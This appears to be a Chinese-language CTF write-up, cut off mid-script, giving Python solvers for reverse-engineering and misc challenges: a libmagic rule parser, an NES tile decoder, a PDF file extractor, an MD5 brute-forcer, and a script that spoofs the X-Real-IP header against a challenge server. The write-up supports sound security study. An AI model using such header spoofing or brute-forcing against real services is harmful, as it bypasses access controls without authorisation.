"./portable_ef3c5f3a7155c5a4c6f0b08606dea575.exe"
 
# 替换为你的程序路径

# 要发送给程序的输入数据

input_data 
=
 
b"Hello, World!\n"
 
# 替换为你的输入数据

print
(
flag
.
decode
(
)
)
```

### magicfile

文件给的主要是libmagic编译的程序 其中加载了自定应的二进制类型的mgc文件

可以参考2023 *CTF的一个类似题目

从程序提取出mgc文件 第二个参数是地址 第三个参数是size

写脚本解析 输出所有规则后 找0x2F为}的

```python
import
 struct

import
 string
f 
=
 
open
(
'./dump'
,
 
'rb'
)

#f = open('./test.magic.mgc', 'rb')

b 
=
 f
.
read
(
0x178
)

indexes 
=
 
[
]

table 
=
 
''

while
 
True
:

 b 
=
 f
.
read
(
0x178
)

 
if
 
len
(
b
)
 
!=
 
0x178
:

 
break

 line 
=
 b
[
:
0x30
]

 _type 
=
 line
[
6
]

 text 
=
 b
[
0xa0
:
]
.
decode
(
)

 
if
(
"Try again"
 
in
 text
)
:

 text 
=
 
"Try again"

 
else
:

 text 
=
 
""

 off 
=
 struct
.
unpack_from
(
'<I'
,
 line
,
 
0x0c
)
[
0
]

 s 
=
 
f'type: 
{
_type
:
02X
}
, off: 
{
off
:
02X
}
, text = '
+
text
.
strip
(
)

 
if
 _type 
==
 
5
:

 s 
+=
 
', str: '
+
line
[
0x20
:
]
.
decode
(
)

 
print
(
s
)

 
elif
 _type 
==
 
1
:

 n1
,
 n2 
=
 line
[
0x18
]
,
 line
[
0x20
]

 v 
=
 n1 
^
 n2
 s 
+=
 
f', byte: 
{
n1
:
02X
}
 
{
n2
:
02X
}
 
{
v
:
02X
}
 
{
chr
(
v
)
}
'

 table 
+=
 
chr
(
v
)

 
if
(
"Try again"
 
in
 text
)
:

 
print
(
s
)

 
# elif _type==3:

 
# if("Try again" not in text):

 
# print(s)

 
# s+=f', default '

 
# print(s)

flag 
=
 
"""type: 01, off: 07, text = , byte: 00 6F 6F o
type: 01, off: 08, text = , byte: 00 55 55 U
type: 01, off: 09, text = , byte: 00 5F 5F _
type: 01, off: 0A, text = , byte: 00 41 41 A
type: 01, off: 0B, text = , byte: 00 52 52 R
type: 01, off: 0C, text = , byte: 00 33 33 3
type: 01, off: 0D, text = , byte: 00 5F 5F _
type: 01, off: 0E, text = , byte: 00 53 53 S
type: 01, off: 0F, text = , byte: 00 4F 4F O
type: 01, off: 10, text = , byte: 00 5F 5F _
type: 01, off: 11, text = , byte: 00 35 35 5
type: 01, off: 12, text = , byte: 00 6D 6D m
type: 01, off: 13, text = , byte: 00 40 40 @
type: 01, off: 14, text = , byte: 00 52 52 R
type: 01, off: 15, text = , byte: 00 37 37 7
type: 01, off: 16, text = , byte: 00 5F 5F _
type: 01, off: 17, text = , byte: 00 54 54 T
type: 01, off: 18, text = , byte: 00 4F 4F O
type: 01, off: 19, text = , byte: 00 5F 5F _
type: 01, off: 1A, text = , byte: 00 63 63 c
type: 01, off: 1B, text = , byte: 00 52 52 R
type: 01, off: 1C, text = , byte: 00 41 41 A
type: 01, off: 1D, text = , byte: 00 43 43 C
type: 01, off: 1E, text = , byte: 00 6B 6B k
type: 01, off: 1F, text = , byte: 00 5F 5F _
type: 01, off: 20, text = , byte: 00 54 54 T
type: 01, off: 21, text = , byte: 00 68 68 h
type: 01, off: 22, text = , byte: 00 31 31 1
type: 01, off: 23, text = , byte: 00 24 24 $
type: 01, off: 24, text = , byte: 00 5F 5F _
type: 01, off: 25, text = , byte: 00 6D 6D m
type: 01, off: 26, text = , byte: 00 40 40 @
type: 01, off: 27, text = , byte: 00 39 39 9
type: 01, off: 28, text = , byte: 00 69 69 i
type: 01, off: 29, text = , byte: 00 43 43 C
type: 01, off: 2A, text = , byte: 00 5F 5F _
type: 01, off: 2B, text = , byte: 00 66 66 f
type: 01, off: 2C, text = , byte: 00 31 31 1
type: 01, off: 2D, text = , byte: 00 6C 6C l
type: 01, off: 2E, text = , byte: 00 65 65 e
type: 01, off: 2F, text = , byte: 00 7D 7D }
"""

for
 i 
in
 flag
.
split
(
"\n"
)
:

 
print
(
i
[
-
1
]
,
end
=
''
)

 

#TPCTF{oU_AR3_SO_5m@R7_TO_cRACk_Th1$_m@9iC_f1le}}

#少了一位 猜一下是 Y
```

### chase

nes逆向使用FCEUX打开运行，发现就是一个吃豆人游戏，一共三段flag，第一段flag需要通关游戏将0x83地址处的内存改为0，这个地址存放的是每一关需要吃到豆的数量

第三段flag直接使用PPU Viewer就可以看见

第二段有点misc的感觉，猜测也是在内存里面只不过不会加载到屏幕上，由于每段flag开头都会有THE FLAG PT我们搜索这几个字符的tile 34 28 25,一共发现两个其实一个是第一段flag，tile D2就是代表字符2 D1也就是字符1

获取到映射关系使用tile查找一下即可获得flag

```python
import
 binascii

data 
=
 
"34282500262C21270030340ED200262F3200392F35002933000112A4000118302C2139D12ED93DD6202DD3333D"

data 
=
 binascii
.
a2b_hex
(
data
)

table 
=
 
{
}

str_1 
=
 
ord
(
"A"
)

for
 i 
in
 
range
(
0x21
,
0x3B
)
:

 table
[
i
]
 
=
 
chr
(
str_1
)

 str_1 
+=
 
1

table
[
0x20
]
 
=
 
"@"

table
[
0
]
 
=
 
" "

table
[
0x3d
]
 
=
 
"_"

str_1 
=
 
ord
(
"0"
)

for
 i 
in
 
range
(
0xD0
,
0xDA
)
:

 table
[
i
]
 
=
 
chr
(
str_1
)

 str_1 
+=
 
1

flag 
=
 
""

for
 i 
in
 
range
(
len
(
data
)
)
:

 
for
 key
,
value 
in
 table
.
items
(
)
:

 
if
 data
[
i
]
 
==
 key
:

 flag 
+=
 value

print
(
flag
)
```

### stone-game

一个捡石子游戏AI脑袋尖尖的,规则为谁最先捡完所有的石头谁赢，题目给了源码py打包成macos的可执行文件，不过没啥用，玩了一下发现第一清空四堆石子AI每次都会清空其余三堆中的任意一堆，那么我们只需要清除最后两堆即可。安装这个逻辑写pwntools交互脚本即可。

```python
from
 pwn 
import
 
*

import
 sys
context
(
log_level
=
"debug"
)

# 服务器地址和端口

HOST 
=
 
"1.95.128.179"

PORT 
=
 
3040

# 游戏逻辑常量

MAX_STONES 
=
 
100

TOTAL_ROUNDS 
=
 
100

WIN_THRESHOLD 
=
 
90

def
 
get_data
(
io
)
:

 
# 获取当前游戏状态

 io
.
recvuntil
(
b"Current stone count:\n"
)

 stones 
=
 
[
]

 
for
 i 
in
 
range
(
7
)
:

 line 
=
 io
.
recvline
(
)
.
decode
(
)
.
strip
(
)

 
print
(
line
)

 stones
.
append
(
int
(
line
.
split
(
":"
)
[
1
]
.
split
(
)
[
0
]
)
)

 
return
 stones

def
 
get_str
(
stones
)
:

 move 
=
 
""

 
for
 i 
in
 
range
(
4
)
:

 move 
+=
 
str
(
stones
[
i
]
)
 
+
 
" "

 move 
+=
 
"0 0 0"

 
return
 move

def
 
play_game
(
io
)
:

 
# 初始化游戏

 io
.
recvuntil
(
b"Press Enter to start..."
)

 io
.
sendline
(
b"\n"
)
 
# 开始游戏

 player_wins 
=
 
0

 
for
 round_num 
in
 
range
(
1
,
 TOTAL_ROUNDS 
+
 
1
)
:

 stones 
=
 get_data
(
io
)

 move 
=
 get_str
(
stones
)

 io
.
recvuntil
(
b"0 1 0 2 0 0 0):\n"
)

 io
.
sendline
(
move
.
encode
(
)
 
+
 
b"\n"
)

 
 io
.
recvuntil
(
b"AI is thinking..."
)

 ai_move_line 
=
 io
.
recvline
(
)
.
decode
(
)
.
strip
(
)

 log
.
info
(
f"AI move: 
{
ai_move_line
}
"
)

 stones 
=
 get_data
(
io
)

 move1 
=
 
""

 
for
 i 
in
 
range
(
7
)
:

 move1 
+=
 
str
(
stones
[
i
]
)
 
+
 
" "

 move1 
=
 move1
[
:
-
1
]

 io
.
sendline
(
move1
.
encode
(
)
 
+
 
b"\n"
)

 
# 检查游戏结果

 io
.
recvuntil
(
b"Current player:"
)

 
if
 
b"You won this round!"
 
in
 io
.
recvline
(
)
:

 player_wins 
+=
 
1

 log
.
info
(
"Player won this round!"
)

 
else
:

 log
.
info
(
"AI won this round!"
)

 log
.
info
(
f"Score after round 
{
round_num
}
: 
{
player_wins
}
/
{
round_num
}
"
)

 
if
 round_num 
<
 TOTAL_ROUNDS
:

 io
.
recvuntil
(
b"Next round starting in 2 seconds..."
)

 time
.
sleep
(
2
)

 
 io
.
recvuntil
(
b"=== Challenge Complete ==="
)

 final_score 
=
 io
.
recvline
(
)
.
decode
(
)
.
strip
(
)

 log
.
info
(
f"Final score: 
{
final_score
}
"
)

 
if
 player_wins 
>=
 WIN_THRESHOLD
:

 flag 
=
 io
.
recvline
(
)
.
decode
(
)
.
strip
(
)

 log
.
success
(
f"Flag: 
{
flag
}
"
)

 
else
:

 log
.
failure
(
"Failed to win enough rounds to get the flag."
)

def
 
main
(
)
:

 
 io 
=
 remote
(
HOST
,
 PORT
)

 
try
:

 play_game
(
io
)

 
except
 Exception 
as
 e
:

 log
.
error
(
f"Error: 
{
e
}
"
)

 
finally
:

 io
.
close
(
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

### linuxpdf

题目下载下来是一个pdf，里面有一段js代码如下，遍历字典中的key获取对应的值去进行Base64解码和解压缩算法

我们复现一下这个算法得出所有的文件，解压出来貌似是一个RISC-V 64架构的虚拟机

```python
import
 base64

import
 zlib

def
 
base64_decode_and_inflate
(
encoded_data
)
:

 
try
:

 compressed_data 
=
 base64
.
b64decode
(
encoded_data
)

 
try
:

 decompressed_data 
=
 zlib
.
decompress
(
compressed_data
)

 
print
(
"数据格式: zlib"
)

 
except
 zlib
.
error
:

 
try
:

 decompressed_data 
=
 zlib
.
decompress
(
compressed_data
,
 
16
 
+
 zlib
.
MAX_WBITS
)

 
print
(
"数据格式: gzip"
)

 
except
 zlib
.
error
:

 
 
try
:

 decompressed_data 
=
 zlib
.
decompress
(
compressed_data
,
 
-
zlib
.
MAX_WBITS
)

 
print
(
"数据格式: raw deflate"
)

 
except
 zlib
.
error 
as
 e
:

 
print
(
f"解压缩失败: 
{
e
}
"
)

 
return
 
None

 
return
 decompressed_data
 
except
 Exception 
as
 e
:

 
print
(
f"解压缩失败: 
{
e
}
"
)

 
return
 
None

with
 
open
(
r"C:\Users\ZhuanZ\Desktop\linux.pdf"
,
'r'
)
 
as
 f
:

 res 
=
 f
.
read
(
)

 start_index 
=
 res
.
find
(
"\"vm_64.cfg\""
)

 ret 
=
 res
[
start_index
:
res
.
find
(
"for \\(let filename i"
)
]
[
:
-
4
]

 list_1 
=
 ret
.
split
(
", "
)

 
for
 i 
in
 
range
(
len
(
list_1
)
)
:

 ret 
=
 list_1
[
i
]
.
split
(
": "
)
[
0
]
.
replace
(
"\""
,
""
)

 data 
=
 list_1
[
i
]
.
split
(
": "
)
[
1
]
.
replace
(
"\""
,
""
)

 res 
=
 base64_decode_and_inflate
(
data
)

 
with
 
open
(
f"
{
ret
}
"
,
"wb"
)
 
as
 f1
:

 f1
.
write
(
res
)
```

在files目录下找纯一个一个看看elf开头的文件，找到一个a9的文件

通过字符串定位和代码分析可以发现是一个md5加密，加密流程是从第n个下表开始加密后续所有的字符。

爆破的时候需要从最后一组开始爆破，我是使用cmd5爆破出最后一组了然后从倒数第二组开始爆破即可。

```python
from
 hashlib 
import
 md5
enc 
=
 
[
56
,
 
248
,
 
138
,
 
59
,
 
197
,
 
112
,
 
33
,
 
15
,
 
138
,
 
141
,
 
149
,
 
88
,
 
91
,
 
70
,
 
176
,
 
101
,
 
0
,
 
131
,
 
5
,
 
90
,
 
232
,
 
12
,
 
220
,
 
139
,
 
213
,
 
147
,
 
120
,
 
184
,
 
98
,
 
141
,
 
115
,
 
63
,
 
203
,
 
0
,
 
250
,
 
125
,
 
175
,
 
251
,
 
215
,
 
172
,
 
236
,
 
19
,
 
176
,
 
105
,
 
93
,
 
147
,
 
90
,
 
4
,
 
188
,
 
15
,
 
0
,
 
194
,
 
156
,
 
192
,
 
253
,
 
56
,
 
1
,
 
199
,
 
253
,
 
211
,
 
21
,
 
199
,
 
130
,
 
153
,
 
155
,
 
212
,
 
203
,
 
0
,
 
43
,
 
162
,
 
208
,
 
26
,
 
241
,
 
45
,
 
155
,
 
227
,
 
26
,
 
43
,
 
68
,
 
50
,
 
60
,
 
26
,
 
79
,
 
71
,
 
0
,
 
221
,
 
238
,
 
186
,
 
240
,
 
2
,
 
82
,
 
122
,
 
158
,
 
173
,
 
120
,
 
189
,
 
22
,
 
104
,
 
69
,
 
115
,
 
204
,
 
0
,
 
191
,
 
149
,
 
184
,
 
153
,
 
52
,
 
161
,
 
181
,
 
85
,
 
225
,
 
9
,
 
15
,
 
236
,
 
223
,
 
211
,
 
218
,
 
159
,
 
0
,
 
182
,
 
66
,
 
44
,
 
48
,
 
176
,
 
41
,
 
56
,
 
83
,
 
95
,
 
142
,
 
100
,
 
141
,
 
96
,
 
168
,
 
123
,
 
148
,
 
0
,
 
8
,
 
193
,
 
183
,
 
102
,
 
67
,
 
175
,
 
141
,
 
213
,
 
12
,
 
176
,
 
109
,
 
127
,
 
221
,
 
60
,
 
248
,
 
237
,
 
0
,
 
66
,
 
214
,
 
151
,
 
25
,
 
249
,
 
112
,
 
136
,
 
240
,
 
101
,
 
64
,
 
244
,
 
18
,
 
220
,
 
23
,
 
6
,
 
251
,
 
0
,
 
161
,
 
242
,
 
61
,
 
166
,
 
22
,
 
21
,
 
64
,
 
14
,
 
123
,
 
217
,
 
234
,
 
114
,
 
214
,
 
53
,
 
103
,
 
235
,
 
0
,
 
78
,
 
36
,
 
111
,
 
10
,
 
93
,
 
211
,
 
206
,
 
89
,
 
70
,
 
95
,
 
243
,
 
208
,
 
46
,
 
196
,
 
249
,
 
132
,
 
0
,
 
184
,
 
207
,
 
37
,
 
249
,
 
99
,
 
232
,
 
233
,
 
244
,
 
195
,
 
253
,
 
218
,
 
52
,
 
246
,
 
240
,
 
26
,
 
53
,
 
0
,
 
45
,
 
152
,
 
216
,
 
32
,
 
131
,
 
92
,
 
117
,
 
169
,
 
249
,
 
129
,
 
173
,
 
77
,
 
184
,
 
38
,
 
191
,
 
142
,
 
0
,
 
112
,
 
46
,
 
173
,
 
8
,
 
163
,
 
221
,
 
86
,
 
179
,
 
19
,
 
76
,
 
124
,
 
56
,
 
65
,
 
166
,
 
82
,
 
170
,
 
0
,
 
210
,
 
213
,
 
87
,
 
182
,
 
19
,
 
102
,
 
43
,
 
146
,
 
243
,
 
153
,
 
214
,
 
18
,
 
251
,
 
145
,
 
89
,
 
30
,
 
0
,
 
228
,
 
66
,
 
43
,
 
99
,
 
32
,
 
237
,
 
152
,
 
158
,
 
126
,
 
60
,
 
185
,
 
127
,
 
54
,
 
156
,
 
186
,
 
56
,
 
0
,
 
113
,
 
128
,
 
53
,
 
134
,
 
198
,
 
112
,
 
89
,
 
221
,
 
163
,
 
37
,
 
37
,
 
206
,
 
132
,
 
76
,
 
80
,
 
121
,
 
0
,
 
131
,
 
179
,
 
113
,
 
128
,
 
29
,
 
10
,
 
222
,
 
7
,
 
181
,
 
196
,
 
245
,
 
30
,
 
140
,
 
98
,
 
21
,
 
226
,
 
0
,
 
176
,
 
209
,
 
180
,
 
136
,
 
91
,
 
194
,
 
253
,
 
197
,
 
166
,
 
101
,
 
38
,
 
105
,
 
36
,
 
72
,
 
108
,
 
95
,
 
0
,
 
121
,
 
44
,
 
158
,
 
127
,
 
5
,
 
196
,
 
7
,
 
197
,
 
111
,
 
59
,
 
236
,
 
76
,
 
167
,
 
229
,
 
193
,
 
113
,
 
0
,
 
56
,
 
85
,
 
229
,
 
165
,
 
187
,
 
193
,
 
203
,
 
225
,
 
138
,
 
110
,
 
171
,
 
93
,
 
217
,
 
124
,
 
6
,
 
60
,
 
0
,
 
136
,
 
109
,
 
69
,
 
224
,
 
69
,
 
27
,
 
187
,
 
167
,
 
192
,
 
52
,
 
31
,
 
233
,
 
10
,
 
149
,
 
79
,
 
52
,
 
0
,
 
58
,
 
67
,
 
124
,
 
190
,
 
101
,
 
145
,
 
234
,
 
52
,
 
137
,
 
100
,
 
37
,
 
133
,
 
110
,
 
174
,
 
123
,
 
101
,
 
0
,
 
52
,
 
48
,
 
73
,
 
103
,
 
160
,
 
103
,
 
48
,
 
138
,
 
118
,
 
112
,
 
31
,
 
5
,
 
192
,
 
102
,
 
133
,
 
81
,
 
0
,
 
214
,
 
175
,
 
124
,
 
79
,
 
237
,
 
207
,
 
43
,
 
103
,
 
119
,
 
223
,
 
142
,
 
131
,
 
201
,
 
50
,
 
248
,
 
131
,
 
0
,
 
223
,
 
136
,
 
147
,
 
30
,
 
126
,
 
239
,
 
223
,
 
204
,
 
43
,
 
184
,
 
13
,
 
74
,
 
79
,
 
87
,
 
16
,
 
251
,
 
0
,
 
203
,
 
15
,
 
200
,
 
19
,
 
117
,
 
90
,
 
69
,
 
206
,
 
89
,
 
132
,
 
191
,
 
186
,
 
21
,
 
132
,
 
124
,
 
30
]

data 
=
 
[
[
0
]
 
*
 
16
 
for
 i 
in
 
range
(
28
)
]

for
 i 
in
 
range
(
28
)
:

 
for
 j 
in
 
range
(
16
)
:

 data
[
i
]
[
j
]
 
=
 enc
[
i 
*
 
17
 
+
 j
]

str
 
=
 
"F}"

for
 j 
in
 
range
(
26
,
-
1
,
-
1
)
:

 
for
 t 
in
 
range
(
32
,
127
)
:

 temp 
=
 
chr
(
t
)
 
+
 
str

 
if
 md5
(
temp
.
encode
(
)
)
.
digest
(
)
 
==
 
bytes
(
data
[
j
]
)
:

 
str
 
=
 temp

print
(
str
)
```

## Misc

### raenil

做完就瞎了

做完就瞎了

给了一个GIF，是被拉伸变形的二维码。

从掩码可以看出左边的图是正着的，右边的是倒着的。

不会p图，硬看然后qrazybox手动恢复，干就完了。

padding bits recovery自动填充一下

然后reed solomon decoder解码就行

### nanonymous spam

观察可以发现，用户名与ip有关，肯定是要伪造ip，但是XFF头好像没用，试了下这里X-Real-IP头可以用。

后面就是找ip和用户名的对应关系。用户名总共由四个部分构成，本来以为就是每个部分对应了一个字典，后来发现中间这四个部分之间存在换位的现象，但实际上用的仍然是四个互不相交的字典，最终测出来具体规律如下：

一个部分用的是一个长度为103的字典，这个部分永远是第一个变化的，因此周期是103个ip；

一个部分用的是一个长度为512的字典，这个部分是第二个变化的，因此周期是103*512个ip；

一个部分用的是一个长度为313的字典，这个部分是第三个变化的，因此周期是103*512*313个ip；

最后一个部分则是每103*512*313个ip变化一次。

前三个部分在第一次发生换位之前就能根据周期很容易地测出来，下面是测最后这个部分所用的脚本，简单来说就是如果发现元素不属于前三个部分的字典，那它就是属于最后这个部分，这样后面不管怎么换位我们都能精准地找到这一部分

```python
import
 requests

import
 re

import
 ipaddress

def
 
increment_ip
(
ip
)
:

 ip_int 
=
 
int
(
ipaddress
.
IPv4Address
(
ip
)
)

 ip_int 
+=
 
103
*
512
*
313

 
if
 ip_int 
>
 
int
(
ipaddress
.
IPv4Address
(
'255.255.255.255'
)
)
:

 
return
 
None

 
return
 
str
(
ipaddress
.
IPv4Address
(
ip_int
)
)

url 
=
 
"http://1.95.184.40:8520/"

headers_template 
=
 
{

 
'X-Real-IP'
:
 
None
,

}

pattern 
=
 re
.
compile
(
r'<h2>Post a Message</h2>\s*<div class="username">User: (.+?)</div>'
,
 re
.
DOTALL
)

current_ip 
=
 
'0.0.0.0'

first
=
[
'Nod'
,
 
'Tap'
,
 
'Liz'
,
 
'Mel'
,
 
'Fig'
,
 
'Rif'
,
 
'Rip'
,
 
'Pud'
,
 
'Foo'
,
 
'Haw'
,
 
'Wef'
,
 
'Kel'
,
 
'Gat'
,
 
'Hod'
,
 
'Mom'
,
 
'Lin'
,
 
'Fez'
,
 
'Rua'
,
 
'Fay'
,
 
'Pat'
,
 
'Ned'
,
 
'Taz'
,
 
'Sid'
,
 
'Mic'
,
 
'Nom'
,
 
'Hab'
,
 
'Rug'
,
 
'Men'
,
 
'Nok'
,
 
'Fun'
,
 
'Pox'
,
 
'Red'
,
 
'Jah'
,
 
'Tet'
,
 
'Hip'
,
 
'Tem'
,
 
'Bad'
,
 
'Mir'
,
 
'Taj'
,
 
'Maf'
,
 
'Rac'
,
 
'Zia'
,
 
'Hea'
,
 
'Fis'
,
 
'Dem'
,
 
'Bim'
,
 
'Gow'
,
 
'Hub'
,
 
'Job'
,
 
'Nex'
,
 
'Jas'
,
 
'Lie'
,
 
'Sim'
,
 
'Poc'
,
 
'Ran'
,
 
'Voa'
,
 
'Gig'
,
 
'Jes'
,
 
'Nie'
,
 
'Lal'
,
 
'Lek'
,
 
'Pen'
,
 
'Cos'
,
 
'Col'
,
 
'Nao'
,
 
'Mop'
,
 
'Bac'
,
 
'Cis'
,
 
'Mor'
,
 
'Vim'
,
 
'Ceo'
,
 
'Gic'
,
 
'Mii'
,
 
'Dep'
,
 
'Len'
,
 
'Few'
,
 
'Lob'
,
 
'Lea'
,
 
'Bec'
,
 
'Mui'
,
 
'Pec'
,
 
'Mab'
,
 
'Her'
,
 
'Tas'
,
 
'Tui'
,
 
'Kun'
,
 
'Vic'
,
 
'Too'
,
 
'Woe'
,
 
'Uav'
,
 
'Dam'
,
 
'Jin'
,
 
'Kaz'
,
 
'Yew'
,
 
'Cid'
,
 
'Jaw'
,
 
'Hay'
,
 
'Gib'
,
 
'Mis'
,
 
'Til'
,
 
'Six'
,
 
'Bot'
,
 
'Guo'
]

second
=
[
'Wim'
,
 
'Het'
,
 
'Fau'
,
 
'Ria'
,
 
'Dio'
,
 
'God'
,
 
'Man'
,
 
'Lim'
,
 
'Fap'
,
 
'Bar'
,
 
'Sot'
,
 
'Uae'
,
 
'Faq'
,
 
'Gum'
,
 
'Doe'
,
 
'Kay'
,
 
'Vol'
,
 
'Bic'
,
 
'Ren'
,
 
'Sox'
,
 
'Ral'
,
 
'Pii'
,
 
'Fol'
,
 
'Noo'
,
 
'Wes'
,
 
'Law'
,
 
'Pic'
,
 
'Zig'
,
 
'Ric'
,
 
'Tad'
,
 
'Pav'
,
 
'Loo'
,
 
'Tea'
,
 
'Koh'
,
 
'Fia'
,
 
'Rep'
,
 
'Soa'
,
 
'Gog'
,
 
'Rim'
,
 
'Nec'
,
 
'Jun'
,
 
'Sus'
,
 
'Roh'
,
 
'Sac'
,
 
'Diy'
,
 
'Gin'
,
 
'Gul'
,
 
'Via'
,
 
'Tec'
,
 
'Mah'
,
 
'Rus'
,
 
'Cal'
,
 
'Wat'
,
 
'Mes'
,
 
'Pam'
,
 
'Sav'
,
 
'Luz'
,
 
'Lac'
,
 
'Jud'
,
 
'Lop'
,
 
'Tub'
,
 
'Lia'
,
 
'Kip'
,
 
'Nau'
,
 
'Loa'
,
 
'Roa'
,
 
'Dos'
,
 
'Nor'
,
 
'Jaz'
,
 
'Fim'
,
 
'Boo'
,
 
'Pad'
,
 
'Duo'
,
 
'Min'
,
 
'Vis'
,
 
'Hux'
,
 
'Cue'
,
 
'Soc'
,
 
'Caw'
,
 
'Rig'
,
 
'Wod'
,
 
'Pag'
,
 
'Tak'
,
 
'Cag'
,
 
'Coe'
,
 
'Lev'
,
 
'Ted'
,
 
'Vax'
,
 
'Peo'
,
 
'Uic'
,
 
'Cus'
,
 
'Huh'
,
 
'Rub'
,
 
'Gia'
,
 
'Raf'
,
 
'Bed'
,
 
'Pei'
,
 
'Sig'
,
 
'Pur'
,
 
'Qin'
,
 
'Dai'
,
 
'Deb'
,
 
'Pof'
,
 
'Neg'
,
 
'Tol'
,
 
'Lux'
,
 
'Jus'
,
 
'Uah'
,
 
'Que'
,
 
'Noe'
,
 
'Lov'
,
 
'Zee'
,
 
'Con'
,
 
'Fey'
,
 
'Soi'
,
 
'Tex'
,
 
'Pin'
,
 
'Kap'
,
 
'Sal'
,
 
'Luo'
,
 
'Tim'
,
 
'Mid'
,
 
'Daw'
,
 
'Had'
,
 
'Gam'
,
 
'Jul'
,
 
'Jie'
,
 
'Wol'
,
 
'Mon'
,
 
'Roc'
,
 
'Rel'
,
 
'Bas'
,
 
'Nou'
,
 
'Reo'
,
 
'Mar'
,
 
'Dao'
,
 
'Niu'
,
 
'Kev'
,
 
'Dee'
,
 
'Wip'
,
 

'Coc'
,
 
'Fes'
,
 
'Rat'
,
 
'Dig'
,
 
'Teu'
,
 
'Mob'
,
 
'Mae'
,
 
'Car'
,
 
'Tux'
,
 
'Dew'
,
 
'Xue'
,
 
'Poi'
,
 
'Sit'
,
 
'Xin'
,
 
'Per'
,
 
'Mos'
,
 
'Top'
,
 
'Gab'
,
 
'Yin'
,
 
'Loi'
,
 
'Jay'
,
 
'Moi'
,
 
'Yeo'
,
 
'Day'
,
 
'Dic'
,
 
'Haq'
,
 
'Dak'
,
 
'Mer'
,
 
'Wii'
,
 
'Pix'
,
 
'Fag'
,
 
'Dog'
,
 
'Por'
,
 
'Nib'
,
 
'Hog'
,
 
'Huw'
,
 
'Voc'
,
 
'Hob'
,
 
'Zep'
,
 
'Neo'
,
 
'Com'
,
 
'Seo'
,
 
'Cur'
,
 
'Mow'
,
 
'Reb'
,
 
'Jim'
,
 
'Noc'
,
 
'Big'
,
 
'Fin'
,
 
'Sek'
,
 
'Fav'
,
 
'Niv'
,
 
'Pom'
,
 
'Pes'
,
 
'Ker'
,
 
'Yao'
,
 
'Coq'
,
 
'Tif'
,
 
'Gem'
,
 
'Cel'
,
 
'Zit'
,
 
'Toc'
,
 
'Jet'
,
 
'Vow'
,
 
'Lon'
,
 
'Rev'
,
 
'Joi'
,
 
'Jem'
,
 
'Wad'
,
 
'Bom'
,
 
'Tar'
,
 
'Pua'
,
 
'Rao'
,
 
'Bio'
,
 
'For'
,
 
'Dec'
,
 
'Win'
,
 
'See'
,
 
'Pup'
,
 
'Mea'
,
 
'Fam'
,
 
'Muh'
,
 
'Doo'
,
 
'Moh'
,
 
'Sam'
,
 
'Maw'
,
 
'Tog'
,
 
'Moe'
,
 
'Tin'
,
 
'Hur'
,
 
'Won'
,
 
'Lox'
,
 
'Poa'
,
 
'Dun'
,
 
'Run'
,
 
'Bil'
,
 
'Vip'
,
 
'Viv'
,
 
'Del'
,
 
'Nae'
,
 
'Zip'
,
 
'Roo'
,
 
'Sum'
,
 
'Leh'
,
 
'Lam'
,
 
'Yoo'
,
 
'Yip'
,
 
'Tow'
,
 
'Pil'
,
 
'Nab'
,
 
'Goi'
,
 
'Gar'
,
 
'Qua'
,
 
'Cor'
,
 
'Hav'
,
 
'Let'
,
 
'Ree'
,
 
'Set'
,
 
'Lee'
,
 
'Cef'
,
 
'Jam'
,
 
'Fal'
,
 
'Daa'
,
 
'Put'
,
 
'Num'
,
 
'Vod'
,
 
'Tis'
,
 
'Cad'
,
 
'Mot'
,
 
'Rit'
,
 
'Lex'
,
 
'Nav'
,
 
'Sia'
,
 
'Lip'
,
 
'Nox'
,
 
'Raj'
,
 
'Pie'
,
 
'Hel'
,
 
'Bam'
,
 
'Fed'
,
 
'Los'
,
 
'Fax'
,
 
'Neh'
,
 

'Jag'
,
 
'Sec'
,
 
'Jap'
,
 
'Sun'
,
 
'Cea'
,
 
'Jug'
,
 
'Sis'
,
 
'Cut'
,
 
'Fit'
,
 
'Fox'
,
 
'Bum'
,
 
'Joh'
,
 
'Lag'
,
 
'Fic'
,
 
'Sae'
,
 
'Gaz'
,
 
'Yuh'
,
 
'Hee'
,
 
'Fae'
,
 
'Caf'
,
 
'Nag'
,
 
'Bay'
,
 
'Ray'
,
 
'Log'
,
 
'Dim'
,
 
'Bag'
,
 
'Gap'
,
 
'San'
,
 
'Sup'
,
 
'Kuo'
,
 
'Wav'
,
 
'Suh'
,
 
'Kal'
,
 
'Tom'
,
 
'Ret'
,
 
'Seb'
,
 
'Wil'
,
 
'Jen'
,
 
'Haz'
,
 
'Cum'
,
 
'Xiv'
,
 
'Pon'
,
 
'Cod'
,
 
'Kit'
,
 
'Biz'
,
 
'Gag'
,
 
'Fen'
,
 
'Leg'
,
 
'Uid'
,
 
'Bod'
,
 
'Peg'
,
 
'Fur'
,
 
'Pip'
,
 
'Vid'
,
 
'Ter'
,
 
'Mol'
,
 
'Yor'
,
 
'Tek'
,
 
'Koo'
,
 
'Sui'
,
 
'Gis'
,
 
'Cia'
,
 
'Jig'
,
 
'Nad'
,
 
'Sin'
,
 
'Wop'
,
 
'Hou'
,
 
'Xii'
,
 
'Mim'
,
 
'Naa'
,
 
'Nia'
,
 
'Fai'
,
 
'Cat'
,
 
'Mio'
,
 
'Vee'
,
 
'Sew'
,
 
'Pal'
,
 
'Bub'
,
 
'Lis'
,
 
'Cac'
,
 
'Bid'
,
 
'Pah'
,
 
'Dip'
,
 
'Goy'
,
 
'Rum'
,
 
'Hoc'
,
 
'Viz'
,
 
'Fog'
,
 
'Tax'
,
 
'Kin'
,
 
'Req'
,
 
'Kik'
,
 
'Coa'
,
 
'Meh'
,
 
'Mum'
,
 
'Lap'
,
 
'Mov'
,
 
'Pir'
,
 
'Bop'
,
 
'Der'
,
 
'Dag'
,
 
'Lei'
,
 
'Jit'
,
 
'Tod'
,
 
'Far'
,
 
'Tig'
,
 
'Tae'
,
 
'Ten'
,
 
'Toe'
,
 
'Sep'
,
 
'Mac'
,
 
'Hua'
,
 
'Vik'
,
 
'Piu'
,
 
'Rar'
,
 
'Hut'
,
 
'New'
,
 
'Pap'
,
 
'Hid'
,
 
'Xia'
,
 
'Hug'
,
 
'Rox'
,
 
'Rey'
,
 
'Meg'
,
 
'Zak'
,
 
'Uas'
,
 
'Dug'
,
 
'Bes'
,
 
'Ton'
,
 
'Lad'
,
 
'Hus'
,
 
'Lew'
,
 
'Jiu'
,
 
'Pub'
,
 
'Buy'
,
 
'Bet'
,
 
'Nog'
,
 
'Yak'
,
 
'Bau'
,
 
'Qol'
,
 
'Yet'
,
 
'Dor'
,
 
'Buh'
,
 

'Baz'
,
 
'Kat'
,
 
